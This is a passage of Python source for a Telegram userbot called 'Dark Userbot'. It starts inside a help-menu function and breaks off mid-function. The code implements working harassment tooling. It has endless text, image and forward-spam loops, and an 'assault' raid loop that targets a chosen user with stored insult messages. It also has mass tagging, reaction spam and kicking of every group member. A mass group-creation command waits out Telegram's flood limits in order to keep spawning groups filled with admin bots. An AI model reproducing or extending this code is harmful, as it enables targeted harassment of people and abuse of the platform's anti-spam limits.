> ❖ **𝟎𝟗 ▸ 𝐒𝐄𝐂𝐔𝐑𝐈𝐓𝐘 & 𝐏𝐑𝐎𝐅𝐈𝐋𝐄** ❖
> ┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄
> 🔐 **`{p}sysinfo`** — *Sʏsᴛᴇᴍ & Uᴘᴛɪᴍᴇ Sᴛᴀᴛs*
> 🔐 **`{p}autofont`** `on/off` — *Sᴛʏʟɪsʜ Tᴇxᴛ Mᴏᴅᴇ*
> 🔐 **`{p}clearfiles`** — *Pᴜʀɢᴇ Tᴇᴍᴘ Fɪʟᴇs*
> 🔐 **`{p}antispam`** | **`{p}autoblock`** — *Sʜɪᴇʟᴅs*
> 🔐 **`{p}copy`** | **`{p}restore`** — *Cʟᴏɴᴇ Pʀᴏғɪʟᴇ*
> 🔐 **`{p}pace`** — *Cᴏɴғɪɢᴜʀᴇ Lᴏᴏᴘ Dᴇʟᴀʏs*"""
        
    elif cmd == "menu10":
        body = f"""
> ❖ **𝟏𝟎 ▸ 𝐔𝐓𝐈𝐋𝐈𝐓𝐈𝐄𝐒 & 𝐅𝐔𝐍** ❖
> ┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄
> ⚙️ **`{p}music`** | **`{p}vn`** — *Yᴛ Aᴜᴅɪᴏ & TTS*
> ⚙️ **`{p}symbol`** | **`{p}tr`** — *Pʀᴇғɪx & Tʀᴀɴsʟᴀᴛᴇ*
> ⚙️ **`{p}steal`** | **`{p}forceburst`** — *Sᴀᴠᴇ & Rᴇᴀᴄᴛ*
> ⚙️ **`{p}countdown`** | **`{p}typing`** — *Bʟᴀsᴛ & Tʏᴘᴇ*
> ⚙️ **`{p}say`** | **`{p}info`** — *Sɪʟᴇɴᴛ Msɢ & Iɴғᴏ*
> ⚙️ **`{p}ping`** | **`{p}status`** | **`{p}exit`** — *Cᴏʀᴇ*"""

    elif cmd == "menu11":
        body = f"""
> ❖ **𝟏𝟏 ▸ 𝐑𝐄𝐀𝐂𝐓𝐈𝐎𝐍𝐒 & 𝐍𝐎𝐓𝐄𝐒** ❖
> ┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄
> 🎭 **`{p}panel`** — *Aᴜᴛᴏ-Rᴇᴀᴄᴛ Cᴏɴᴛʀᴏʟ Pᴀɴᴇʟ*
> 🎭 **`{p}autoreact`** | **`{p}sar`** — *Oᴜᴛɢᴏɪɴɢ Rᴇᴀᴄᴛs*
> 🎭 **`{p}spyreact`** | **`{p}myreact`** — *Cᴜsᴛᴏᴍ Rᴇᴀᴄᴛs*
> 🎭 **`{p}notesadd`** | **`{p}noteslist`** | **`{p}notesdelete`**
> 🎭 **`{p}away`** | **`{p}online`** — *Sᴛᴇᴀʟᴛʜ AFK Mᴏᴅᴇ*"""
        
    elif cmd == "menu12":
        body = f"""
> ❖ **𝟏𝟐 ▸ 𝐊𝐈𝐋𝐋 𝐂𝐎𝐌𝐌𝐀𝐍𝐃𝐒 𝐏𝟏** ❖
> ┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄
> ☠️ **`{p}stopassault`** — *Sᴛᴏᴘ Assᴀᴜʟᴛ*
> ☠️ **`{p}stoptextloop`** — *Sᴛᴏᴘ TᴇxᴛLᴏᴏᴘ*
> ☠️ **`{p}stopimgloop`** — *Sᴛᴏᴘ IᴍɢLᴏᴏᴘ*
> ☠️ **`{p}stopemoloop`** — *Sᴛᴏᴘ EᴍᴏLᴏᴏᴘ*
> ☠️ **`{p}stopmix`** | **`{p}stopcspam`** | **`{p}stopfspam`** — *Sᴛᴏᴘ Mɪx/Csᴘᴀᴍ/Fsᴘᴀᴍ*
> ☠️ **`{p}stopai`** | **`{p}sairoast`** — *Sᴛᴏᴘ Aɪ*
> ☠️ **`{p}unslide`** | **`{p}unswipe`** — *Sᴛᴏᴘ Sʟɪᴅᴇ/Sᴡɪᴘᴇ*
> ☠️ **`{p}stopreplyloop`** | **`{p}stoppingall`** — *Sᴛᴏᴘ Lᴏᴏᴘs*"""

    elif cmd == "menu13":
        body = f"""
> ❖ **𝟏𝟑 ▸ 𝐊𝐈𝐋𝐋 𝐂𝐎𝐌𝐌𝐀𝐍𝐃𝐒 𝐏𝟐** ❖
> ┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄
> ☠️ **`{p}unmuteall`** — *Uɴᴍᴜᴛᴇ Aʟʟ Iɴ Gᴄ*
> ☠️ **`{p}stopgcname`** | **`{p}stopgcpfp`** — *Sᴛᴏᴘ Gᴄ Lᴏᴏᴘs*
> ☠️ **`{p}kickall`** — *Kɪᴄᴋ Aʟʟ Mᴇᴍʙᴇʀs*
> ☠️ **`{p}stopraids`** | **`{p}stopreply`** — *Kɪʟʟ Pᴀssɪᴠᴇ Rᴀɪᴅs*
> ☠️ **`{p}sreply`** | **`{p}srs`** | **`{p}sheart`** | **`{p}sxreply`** | **`{p}sflag`**
> ☠️ **`{p}unslideall`** — *Rᴇsᴇᴛ Aʟʟ Sʟɪᴅᴇs*
> ☠️ **`{p}killall`** | **`{p}superstop`** — *Mᴀsᴛᴇʀ Kɪʟʟ Sᴡɪᴛᴄʜ*"""
        
    else:
        body = f"""
> ❖ **D A R K** ❖
> ┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄
> ◈ **`{p}menu1`**  » *Aᴄᴛɪᴠᴇ Assᴀᴜʟᴛs*
> ◈ **`{p}menu2`**  » *Pᴀssɪᴠᴇ Rᴀɪᴅs*
> ◈ **`{p}menu3`**  » *Aᴜᴛᴏᴍᴀᴛɪᴏɴ & Lᴏᴏᴘs*
> ◈ **`{p}menu4`**  » *Tᴀʀɢᴇᴛ & Sʟɪᴅᴇ*
> ◈ **`{p}menu5`**  » *Gʀᴏᴜᴘ & Aᴅᴍɪɴ*
> ◈ **`{p}menu6`**  » *Mᴜᴛᴇ & Mᴇᴅɪᴀ*
> ◈ **`{p}menu7`**  » *Sᴜᴅᴏ & Bᴏᴛs*
> ◈ **`{p}menu8`**  » *Aɪ & Nᴇᴜʀᴀʟ Nᴇᴛ*
> ◈ **`{p}menu9`**  » *Sᴇᴄᴜʀɪᴛʏ & Pʀᴏғɪʟᴇ*
> ◈ **`{p}menu10`** » *Uᴛɪʟɪᴛɪᴇs & Fᴜɴ*
> ◈ **`{p}menu11`** » *Rᴇᴀᴄᴛɪᴏɴs & Nᴏᴛᴇs*
> ◈ **`{p}menu12`** » *Kɪʟʟ Cᴏᴍᴍᴀɴᴅs P1*
> ◈ **`{p}menu13`** » *Kɪʟʟ Cᴏᴍᴍᴀɴᴅs P2*"""

    footer = f"""
┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
   👑 **𝐎𝐰𝐧𝐞𝐫:** `@darkhufrr`  •  **@drkdreamp**
┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛"""

    menu_text = header + "\n" + body + "\n" + footer
    await safe_edit(event, menu_text, use_font=False)
    
    # Auto delete after 30 seconds
    await asyncio.sleep(30)
    try:
        await event.delete()
    except Exception:
        pass

@register_cmd("symbol")
async def cmd_prefix(event, arg, state):
    if not arg: return await safe_edit(event, f" {state.prefix}\n{state.prefix}symbol <sym|reset>")
    a = arg.strip().split()[0]
    if a.lower() == "reset":
        state.prefix = "."
        return await safe_edit(event, f" {state.prefix}")
    if len(a) > 3: return await safe_edit(event, " MAX 3 CHARS")
    old = state.prefix
    state.prefix = a
    await safe_edit(event, f" {old} → {state.prefix}")

@register_cmd("pace")
async def cmd_delay(event, arg, state):
    cid = event.chat_id
    args = arg.strip().split()
    tasks = list(state.delays.keys())
    if not args:
        lines = [" DELAYS:"]
        for t in tasks: lines.append(f"  {t}: {state.get_delay(t):.2f}s")
        return await safe_edit(event, "\n".join(lines))
    if args[0].lower() == "reset":
        state.delays = {"spam": 1.2, "picspam": 1.5, "slide": 1.2, "tagall": 5.0, "raid": 1.2}
        return await safe_edit(event, "RESET ALL")
    if len(args) >= 2:
        task, val = args[0].lower(), args[1].lower()
        if task not in state.delays: return await safe_edit(event, f"VALID: {' '.join(tasks)}")
        try:
            s = float(val)
            state.delays[task] = max(0.0, s)
            return await safe_edit(event, f" {task}={s:.2f}s")
        except ValueError: return await safe_edit(event, " INVALID NUMBER")

@register_cmd("textloop")
async def cmd_spam_u(event, arg, state):
    if not arg: return await safe_edit(event, " Missing text configuration loops context.")
    await state.start_task("spam", spam_loop(event.client, event.chat_id, arg, state))
    await safe_edit(event, f"SPAM delay:{state.get_delay('spam'):.2f}s")

@register_cmd("stoptextloop")
async def cmd_dspam_u(event, _, state):
    await safe_edit(event, " STOPPED" if await state.stop_task("spam") else " NOT RUNNING")

@register_cmd(["fspam", "fwdspam"], needs_reply=True)
async def cmd_fspam_u(event, arg, state):
    reply = await event.get_reply_message()
    if not reply:
        return await safe_edit(event, "❌ **Reply to any message first to start forward spam!**")
    raw = (arg or "").strip()
    max_count = int(raw) if raw.isdigit() and int(raw) > 0 else 0
    task_key = f"fspam_{event.chat_id}"
    await state.start_task(task_key, fspam_loop(event.client, event.chat_id, reply.chat_id, reply.id, max_count, state))
    mode_lbl = f"{max_count}x" if max_count > 0 else "Infinite"
    await safe_edit(event, f"⏩ **FSPAM STARTED ({mode_lbl})** | delay: `{state.get_delay('spam'):.2f}s`")

@register_cmd(["stopfspam", "stopfwdspam", "dfspam"])
async def cmd_stopfspam_u(event, _, state):
    task_key = f"fspam_{event.chat_id}"
    stopped = await state.stop_task(task_key)
    await safe_edit(event, "🛑 **FSPAM STOPPED**" if stopped else "⚠️ **FSPAM NOT RUNNING**")

@register_cmd("automassgc")
async def cmd_auto_mass_gc_Dark(event, arg, state):
    base_name = arg.strip() if arg else "Dark Sector"
    await safe_edit(event, " ⚙️ INITIALIZING AUTO CREATOR (ONE-BY-ONE SAFE MODE)...")
    success_count = 0
    
    for i in range(1, 101):
        try:
            gc_title = f"💠 {base_name} [{i}]"
            result = await event.client(functions.channels.CreateChannelRequest(
                title=gc_title, 
                about="Automated Structural Grid Created By Dark Userbot.", 
                megagroup=True
            ))
            chat_id = result.chats[0].id
            
            for bot_username in Dark_BOTS:
                try:
                    await event.client(functions.channels.InviteToChannelRequest(channel=chat_id, users=[bot_username]))
                    await asyncio.sleep(1.0) 
                    
                    await event.client(functions.channels.EditAdminRequest(
                        channel=chat_id, user_id=bot_username, 
                        admin_rights=ChatAdminRights(
                            change_info=True, post_messages=True, edit_messages=True, 
                            delete_messages=True, ban_users=True, invite_users=True, 
                            pin_messages=True, add_admins=False, manage_call=True
                        ), rank="Bot By Dark 💠"
                    ))
                    await asyncio.sleep(1.0) 
                except FloodWaitError as fw:
                    await asyncio.sleep(fw.seconds + 2)
                except Exception:
                    pass
                    
            success_count += 1
            if success_count % 3 == 0: 
                await safe_edit(event, f" DEPLOYED: {success_count}/100 SECTORS WITH BOTS FULLY ARMED.")
            
            await asyncio.sleep(5.0) 
            
        except FloodWaitError as fw: 
            await safe_edit(event, f"⏳ Bypassing Flood Wait for {fw.seconds} seconds...")
            await asyncio.sleep(fw.seconds + 2)
        except Exception: 
            continue
            
    await safe_edit(event, f" CORE MATRIX RE-CONFIGURED: {success_count} GROUPS WITH ARMY BOTS ACTIVATED.")

@register_cmd("kickall", group_only=True)
async def cmd_kickall_Dark(event, _, state):
    if not is_sudo(event.sender_id) and event.sender_id != state.owner_id:
        return await safe_edit(event, "❌ **Only the Owner can use kickall.**")
    
    await safe_edit(event, "⚠️ **Initiating Mass Kick Protocol (One-by-One)...**")
    
    actions = []
    async for user in event.client.iter_participants(event.chat_id):
        if user.bot or is_sudo(user.id) or user.id == state.owner_id:
            continue
        
        def make_action(uid):
            return lambda: event.client.kick_participant(event.chat_id, uid)
        
        actions.append(make_action(user.id))
    
    await safe_execute_one_by_one(event.client, actions, delay=1.0)
    
    await safe_edit(event, f"✅ **Mass Kick Complete!** Processed `{len(actions)}` users safely.")

@register_cmd("copytext", needs_reply=True)
async def cmd_copytext_Dark(event, arg, state):
    reply = await event.get_reply_message()
    
    if not reply or not reply.text:
        return await safe_edit(event, "❌ **Context missing:** Please reply to a text message to extract its contents.")

    target_loop = arg.strip().lower()
    valid_loops = ["slide", "reply", "raid"]
    
    if target_loop not in valid_loops:
        return await safe_edit(event, f"❌ **Invalid target matrix.**\nUsage: `.copytext <slide/reply/raid>`")

    new_text = reply.text
    preview = new_text[:40] + "..." if len(new_text) > 40 else new_text

    if target_loop == "slide":
        slide_messages.append(new_text)
        await safe_edit(event, f"✅ **BUFFER LOADED:** Text copied and injected into the **Slide** pool.\n📝 `{preview}`")
        
    elif target_loop == "reply":
        reply_list.append(new_text)
        reply_texts.append(new_text)
        await safe_edit(event, f"✅ **BUFFER LOADED:** Text copied and injected into the **Passive Reply** matrices.\n📝 `{preview}`")
        
    elif target_loop == "raid":
        cfg = state.raid_cfg.setdefault(event.chat_id, {"texts": list(DEFAULT_RAID_TEXTS)})
        formatted_text = f" {{name}} {new_text}"
        cfg["texts"].append(formatted_text)
        await safe_edit(event, f"✅ **BUFFER LOADED:** Text copied and injected into the **Active Assault (Raid)** profile.\n📝 `{preview}`")

@register_cmd("bots", group_only=True)
async def cmd_invite_bots_user(event, _, state):
    db = load_db()
    saved_bots = db.get(str(state.owner_id), {}).get("saved_bots", [])
    bot_list = saved_bots if saved_bots else Dark_BOTS
    
    if not bot_list:
        return await safe_edit(event, "❌ **No bots found in your saved list.**")
        
    await safe_edit(event, f"⏳ **Adding {len(bot_list)} bots into the chat...**")
    count = 0
    for bot_username in bot_list:
        with suppress(Exception):
            await event.client(functions.channels.InviteToChannelRequest(channel=event.chat_id, users=[bot_username]))
            count += 1
            await asyncio.sleep(0.5)
            
    await safe_edit(event, f"✅ **Successfully added `{count}/{len(bot_list)}` bots to the group!**")

@register_cmd("promotebots", group_only=True)
async def cmd_promote_bots_user(event, _, state):
    db = load_db()
    saved_bots = db.get(str(state.owner_id), {}).get("saved_bots", [])
    bot_list = saved_bots if saved_bots else Dark_BOTS
    
    if not bot_list:
        return await safe_edit(event, "❌ **No bots found in your saved list.**")
        
    await safe_edit(event, f"⏳ **Promoting {len(bot_list)} bots to Admin...**")
    count = 0
    for bot_username in bot_list:
        try:
            # FIX: Username ko pehle valid entity mein resolve karo
            bot_entity = await event.client.get_input_entity(bot_username)
            
            await event.client(functions.channels.EditAdminRequest(
                channel=event.chat_id, 
                user_id=bot_entity, 
                admin_rights=ChatAdminRights(
                    change_info=True, post_messages=True, edit_messages=True, 
                    delete_messages=True, ban_users=True, invite_users=True, 
                    pin_messages=True, add_admins=False, manage_call=True
                ), 
                rank="Bot 💠"
            ))
            count += 1
            await asyncio.sleep(0.5)
        except Exception as e:
            print(f"Failed to promote {bot_username}: {e}")
            pass
            
    await safe_edit(event, f"✅ **Successfully promoted `{count}/{len(bot_list)}` bots!**")

@register_cmd("imgloop")
async def cmd_picspam_u(event, arg, state):
    cid = event.chat_id
    args = arg.strip().split()
    sub = args[0].lower() if args else ""
    if sub == "status":
        cfg = state.picspam_cfg.get(cid)
        return await safe_edit(event, f" PICSPAM Status: {bool(cfg)}")
    if sub == "clear":
        state.picspam_cfg.pop(cid, None)
        return await safe_edit(event, " PICSPAM CONFIG CLEARED")
    reply = await event.get_reply_message()
    if reply and reply.media:
        state.picspam_cfg[cid] = {"file_id": reply.media, "caption": arg}
        await state.start_task("picspam", picspam_loop(event.client, cid, reply.media, arg, state))
        return await safe_edit(event, " PICSPAM STARTED")
    cfg = state.picspam_cfg.get(cid)
    if cfg and cfg.get("file_id"):
        await state.start_task("picspam", picspam_loop(event.client, cid, cfg["file_id"], cfg.get("caption", ""), state))
        return await safe_edit(event, " PICSPAM STARTED CACHED PROFILE")
    await safe_edit(event, " Reply to graphic asset layout file.")

@register_cmd("stopimgloop")
async def cmd_dpicspam_u(event, _, state):
    await safe_edit(event, " PICSPAM STOPPED" if await state.stop_task("picspam") else " NOT RUNNING")

@register_cmd("killall")
async def cmd_global_kill_switch_Dark(event, _, state):
    await safe_edit(event, " ⚠️ INITIATING ACC SECTOR SHUTDOWN PROTOCOL...")
    killed_tasks = 0
    for name in list(state.running_tasks.keys()):
        if await state.stop_task(name): killed_tasks += 1
    if state.FASTGC_STATE.get("active"):
        state.FASTGC_STATE["active"] = False
        with suppress(Exception): state.FASTGC_STATE["task"].cancel()
        killed_tasks += 1
    state.swipe_active.clear()
    state.spam_active.clear()
    state.ai_chat_active.clear()
    state.downloading_music.clear()
    await safe_edit(event, f" ☠️ PURGE COMPLETE: {killed_tasks} CURRENT ACCOUNT TASKS KILLED.")

@register_cmd("replyloop")
async def cmd_slide_u(event, arg, state):
    if not event.is_reply: return await safe_edit(event, "REPLY TO A MESSAGE FIRST")
    reply = await event.get_reply_message()
    await state.start_task("slide", slide_loop(event.client, event.chat_id, reply.id, arg or "👾", state))
    await safe_edit(event, " SLIDE TARGET ENGAGED")

@register_cmd("stopreplyloop")
async def cmd_dslide_u(event, _, state):
    await safe_edit(event, " STOPPED" if await state.stop_task("slide") else " NOT RUNNING")

@register_cmd("pingall")
async def cmd_tagall_u(event, arg, state):
    if not event.is_group: return await safe_edit(event, " GROUPS ONLY")
    await state.start_task("tagall", tagall_loop(event.client, event.chat_id, arg or "📢", state))
    await safe_edit(event, "TAGALL ENGAGED")

@register_cmd("stoppingall")
async def cmd_dtagall_u(event, _, state):
    await safe_edit(event, "STOPPED" if await state.stop_task("tagall") else " NOT RUNNING")

@register_cmd("loopclean")
async def cmd_clean_u(event, _, state):
    n = 0
    for name in list(state.running_tasks.keys()):
        if await state.stop_task(name): n += 1
    await safe_edit(event, f" STOPPED {n} ACTIVE ACCOUNT TASK(S)")

@register_cmd("assault")
async def cmd_raid_u(event, arg, state):
    cid = event.chat_id
    args = arg.strip().split()
    sub = args[0].lower() if args else ""
    if sub == "list": return await safe_edit(event, f" RAID SEQUENCES LOADED GENERICS ACTIVE.")
    if sub == "add" and len(args) >= 2:
        cfg = state.raid_cfg.setdefault(cid, {"texts": list(DEFAULT_RAID_TEXTS)})
        cfg.setdefault("texts", list(DEFAULT_RAID_TEXTS)).append(arg[3:].strip())
        return await safe_edit(event, " ENTRY LOADED INTO STRUCTURAL BUFFER PROFILE")
    if sub == "clear":
        state.raid_cfg.pop(cid, None)
        return await safe_edit(event, " PAYLOAD CYCLE RE-CONFIGURED TO GENERICS")
    res = await resolve_user(event, arg)
    if not res: return await safe_edit(event, " Define targeted signature reference target.")
    tid, tname = res
    if is_sudo(tid): return await safe_edit(event, " Node bypass credentials prevent operations.")
    reply = await event.get_reply_message()
    rid = reply.id if reply else 0
    
    await state.start_task("raid", raid_loop(event.client, cid, tid, tname, rid, state))
    await safe_edit(event, "Assault Execution Matrix Engaged.")

AUTO_RESPONDERS = {}

@register_cmd("autorespond")
async def cmd_autorespond(event, arg, state):
    p = state.prefix
    args = arg.split(maxsplit=1)
    
    if not args:
        chat_id = event.chat_id
        if chat_id in AUTO_RESPONDERS:
            del AUTO_RESPONDERS[chat_id]
            await safe_edit(event, "❌ Auto-responder disabled for this chat.")
        else:
            await safe_edit(event, f"💡 Usage: `{p}autorespond [trigger] | [response]` or reply to set.")
        return

    if "|" in arg:
        trigger, response = arg.split("|", 1)
        trigger = trigger.strip().lower()
        response = response.strip()
        
        chat_id = event.chat_id
        if chat_id not in AUTO_RESPONDERS:
            AUTO_RESPONDERS[chat_id] = {}
            
        AUTO_RESPONDERS[chat_id][trigger] = response
        await safe_edit(event, f"✅ Auto-responder set!\nTrigger: `{trigger}`\nResponse: `{response}`")
    else:
        await safe_edit(event, f"⚠️ Invalid format! Use: `{p}trigger | response`")

@register_cmd("stopautorespond")
async def cmd_stopautorespond(event, arg, state):
    chat_id = event.chat_id
    if 'AUTO_RESPONDERS' in globals() and chat_id in AUTO_RESPONDERS:
        del AUTO_RESPONDERS[chat_id]
        await safe_edit(event, "✅ Auto-responder disabled for this chat.")
    else:
        await safe_edit(event, "⚠️ No active auto-responder found for this chat.")

@register_cmd("stopassault")
async def cmd_draid_u(event, _, state):
    if await state.stop_task("raid"):
        await safe_edit(event, "✅ **Assault Matrix Stopped Successfully.**")
    else:
        await safe_edit(event, "❌ **No active assault running right now.**")

@register_cmd("ownergcarmy")
async def cmd_owner_gc_army_Dark(event, _, state):
    await safe_edit(event, " SCANNING MATRIX FOR CREATOR/OWNER GROUPS...")
    owner_chats_count = 0
    total_bots_added = 0
    try:
        async for dialog in event.client.iter_dialogs():
            if dialog.is_group:
                chat_id = dialog.id
                with suppress(Exception):
                    participant = await event.client.get_permissions(chat_id, 'me')
                    if getattr(participant, 'is_creator', False):
                        owner_chats_count += 1
                        for bot_username in Dark_BOTS:
                            try:
                                with suppress(Exception): await event.client(functions.channels.InviteToChannelRequest(channel=chat_id, users=[bot_username]))
                                await event.client(functions.channels.EditAdminRequest(channel=chat_id, user_id=bot_username, admin_rights=ChatAdminRights(change_info=True, post_messages=True, edit_messages=True, delete_messages=True, ban_users=True, invite_users=True, pin_messages=True, add_admins=False, manage_call=True), rank="Bot By Dark 💠"))
                                total_bots_added += 1
                                await asyncio.sleep(0.4)
                            except Exception: continue
                        await safe_edit(event, f" ARMED SECTOR: {owner_chats_count} OWNER GROUPS CONFIGURING...")
    except FloodWaitError as fw: await asyncio.sleep(fw.seconds + 2)
    await safe_edit(event, f" DEPLOYED: {total_bots_added} BOTS FULLY INSTALLED ACROSS {owner_chats_count} CREATOR SECTORS.")

@register_cmd("wipehistory")
async def cmd_ghost_u(event, arg, state):
    cid = event.chat_id
    args = arg.strip().split()
    sub = args[0].lower() if args else ""
    cfg = state.ghost_cfg.setdefault(cid, {"targets": []})
    if sub in ("off", "stop"):
        await state.stop_task("ghost")
        cfg["targets"] = []
        return await safe_edit(event, " CLEARED")
    res = await resolve_user(event, arg)
    if not res: return await safe_edit(event, " Pin active baseline target user tracker.")
    tid, tname = res
    if tid not in cfg["targets"]:
        cfg["targets"].append(tid)
        await state.start_task("ghost", ghost_loop(event.client, cid, state))
        return await safe_edit(event, f" GHOSTING INTERACTION STAMP MATRIX SECURED FOR: {tname}")

@register_cmd("forceburst")
async def cmd_react_u(event, arg, state):
    args = arg.strip().split()
    if not args: return await safe_edit(event, "❌ Specify action parameters context baseline.")
    emoji = args[0]
    reply = await event.get_reply_message()
    if reply: await do_react(event.client, event.chat_id, reply.id, emoji)
    if event.out: await event.delete()

@register_cmd("stopburst")
async def cmd_dreact_u(event, _, state):
    state.react_cfg.pop(event.chat_id, None)
    await safe_edit(event, "✅ Reaction payload structure cleared.")

@register_cmd("superstop")
async def cmd_super_stop_Dark(event, _, state):
    await safe_edit(event, " ⚠️ INITIATING EMERGENCY SUPERSTOP MATRIX...")
    terminated_loops = 0
    for name in list(state.running_tasks.keys()):
        if await state.stop_task(name): terminated_loops += 1
    if state.FASTGC_STATE.get("active"):
        state.FASTGC_STATE["active"] = False
        with suppress(Exception): state.FASTGC_STATE["task"].cancel()
        terminated_loops += 1
    state.swipe_active.clear()
    state.spam_active.clear()
    state.ai_chat_active.clear()
    state.downloading_music.clear()
    state.slide_targets.clear()
    await safe_edit(event, f" ☠️ SYSTEM PURGE COMPLETE: {terminated_loops} SECTOR OPERATIONS TERMINATED.")

@register_cmd("spyreact")
async def cmd_autoreact_u(event, arg, state):
    args = arg.strip().split()
    if not args: return await safe_edit(event, " Missing Evaluation Parameters Registry.")
    emoji = args[0]
    state.react_cfg[event.chat_id] = {"emoji": emoji, "self_react": False}
    await safe_edit(event, f" System Context Registry Profile Enforced Via: {emoji}")

@register_cmd("myreact")
async def cmd_selfreact_u(event, arg, state):
    cfg = state.react_cfg.setdefault(event.chat_id, {"emoji": "❤️,😹،😰,🙄,😵‍💫,🤮,😡,😢,💔,😭,🤣,🩷,🩵,😁,⚡,😂,👻,💀", "self_react": False})
    cfg["self_react"] = (arg == "on")
    await safe_edit(event, " Outgoing Interactive Reaction Configuration Synchronized.")

@register_cmd("mutechat")
async def cmd_mutechat_Dark(event, _, state):
    state.auto_delete_chats[event.chat_id] = True
    await safe_edit(event, " Group Muted SUCCESSFULLY (AUTO DELETE ON)")

@register_cmd("unmutechat")
async def cmd_unmutechat_Dark(event, _, state):
    state.auto_delete_chats[event.chat_id] = False
    state.muted_users.clear()
    await safe_edit(event, " Group Unmuted (AUTO DELETE OFF)")

@register_cmd("mute")
async def cmd_mute_local(event, arg, state):
    res = await resolve_user(event, arg)
    if not res: return await safe_edit(event, " Specify user to mute.")
    uid, name = res
    state.muted_users.add(uid)
    await safe_edit(event, f" {name} Muted IN THIS CHAT SESSION.")

@register_cmd("unmute")
async def cmd_unmute_local(event, arg, state):
    res = await resolve_user(event, arg)
    if not res: return await safe_edit(event, " Specify user to unmute.")
    uid, name = res
    state.muted_users.discard(uid)
    await safe_edit(event, f" {name} Unmuted IN THIS CHAT SESSION.")

@register_cmd("gmute")
async def cmd_gmute_Dark(event, arg, state):
    res = await resolve_user(event, arg)
    if not res: return await safe_edit(event, " Specify user to gmute.")
    uid, name = res
    state.global_muted.add(uid)
    await safe_edit(event, f" {name} Global Muted!")

@register_cmd("gunmute")
async def cmd_gunmute_Dark(event, arg, state):
    res = await resolve_user(event, arg)
    if not res: return await safe_edit(event, " Specify user to gunmute.")
    uid, name = res
    state.global_muted.discard(uid)
    await safe_edit(event, f" {name} Global Unmuted.")

@register_cmd("mutelist")
async def cmd_mutelist_Dark(event, _, state):
    local = list(state.muted_users)
    glob = list(state.global_muted)
    text = f"🚫 **MUTED USERS REGISTRY:**\n\n**Local:** {local if local else 'None'}\n**Global:** {glob if glob else 'None'}"
    await safe_edit(event, text)

@register_cmd("ext", group_only=True)
async def cmd_ext_Dark(event, _, state):
    await safe_edit(event, " ENFORCING PROTOCOL: BLOCKING ALL MEMBERS...")
    try:
        await event.client(functions.channels.EditChatDefaultBannedRightsRequest(channel=event.chat_id, banned_rights=ChatBannedRights(until_date=None, send_messages=True, send_media=True, send_stickers=True, send_gifs=True)))
        await safe_edit(event, " SYSTEM SHUTDOWN: CHAT MUTED FOR EVERYONE.")
    except Exception as e: await safe_edit(event, f"Error: `{str(e)[:40]}`")

@register_cmd("unmuteall", group_only=True)
async def cmd_unmuteall_Dark(event, _, state):
    await safe_edit(event, " RESTORING GC CREDENTIALS...")
    try:
        await event.client(functions.channels.EditChatDefaultBannedRightsRequest(channel=event.chat_id, banned_rights=ChatBannedRights(until_date=None, send_messages=False)))
        await safe_edit(event, " CHAT RESTORED: EVERYONE CAN SPEAK NOW.")
    except Exception as e: await safe_edit(event, f"Error: `{str(e)[:40]}`")

@register_cmd("del")
async def cmd_del_msgs(event, arg, state):
    count = 1
    if arg and arg.isdigit(): count = int(arg)
    if event.is_reply:
        reply = await event.get_reply_message()
        await event.client.delete_messages(event.chat_id, [reply.id, event.id])
    else:
        async for msg in event.client.iter_messages(event.chat_id, limit=count):
            if msg.out: await msg.delete()

@register_cmd("kick", needs_reply=True)
async def cmd_kick(event, arg, state):
    res = await resolve_user(event, arg)
    if not res: return await safe_edit(event, " Target not resolved.")
    try:
        await event.client.kick_participant(event.chat_id, res[0])
        await safe_edit(event, f" Kicked: {res[1]}")
    except Exception as e: await safe_edit(event, f"Error: `{str(e)[:40]}`")

@register_cmd("ban", needs_reply=True)
async def cmd_ban(event, arg, state):
    res = await resolve_user(event, arg)
    if not res: return await safe_edit(event, " Target not resolved.")
    try:
        await event.client(functions.channels.EditBannedRequest(channel=event.chat_id, participant=res[0], banned_rights=ChatBannedRights(until_date=None, view_messages=True, send_messages=True)))
        await safe_edit(event, f" Banned: {res[1]}")
    except Exception as e: await safe_edit(event, f"Error: `{str(e)[:40]}`")

@register_cmd("unban", needs_reply=True)
async def cmd_unban(event, arg, state):
    res = await resolve_user(event, arg)
    if not res: return await safe_edit(event, " Target not resolved.")
    try:
        await event.client(functions.channels.EditBannedRequest(channel=event.chat_id, participant=res[0], banned_rights=ChatBannedRights(until_date=None, view_messages=False)))
        await safe_edit(event, f" Unbanned: {res[1]}")
    except Exception as e: await safe_edit(event, f"Error: `{str(e)[:40]}`")

@register_cmd("removebots", group_only=True)
async def cmd_remove_bots_Dark(event, _, state):
    await safe_edit(event, " CLEANING BOT FOOTPRINTS...")
    try:
        async for user in event.client.iter_participants(event.chat_id):
            if user.bot:
                with suppress(Exception): await event.client.kick_participant(event.chat_id, user.id)
        await safe_edit(event, " ALL BOTS REMOVED FROM SECTOR.")
    except Exception as e: await safe_edit(event, f"Error: `{str(e)[:40]}`")

@register_cmd("giveadmin", needs_reply=True)
async def cmd_giveadmin_Dark(event, arg, state):
    res = await resolve_user(event, arg)
    if not res: return await safe_edit(event, " Target user context empty.")
    try:
        await event.client(functions.channels.EditAdminRequest(channel=event.chat_id, user_id=res[0], admin_rights=ChatAdminRights(change_info=True, post_messages=True, edit_messages=True, delete_messages=True, ban_users=True, invite_users=True, pin_messages=True, add_admins=False, manage_call=True), rank="Admin By Dark"))
        await safe_edit(event, f" FULL ADMIN ACCESS GRANTED TO: {res[1]}")
    except Exception as e: await safe_edit(event, f"Error: `{str(e)[:40]}`")

@register_cmd("slide", needs_reply=True)
async def cmd_targetslide_Dark(event, arg, state):
    res = await resolve_user(event, arg)
    if not res: return await safe_edit(event, " Pin identity profile tracker.")
    state.slide_targets.setdefault(event.chat_id, {})[res[0]] = True
    await safe_edit(event, f" SLIDE ENGINE ENGAGED ON NODE: {res[1]}")

@register_cmd("unslide", needs_reply=True)
async def cmd_releaseslide_Dark(event, arg, state):
    res = await resolve_user(event, arg)
    if not res: return await safe_edit(event, " Pin identity profile tracker.")
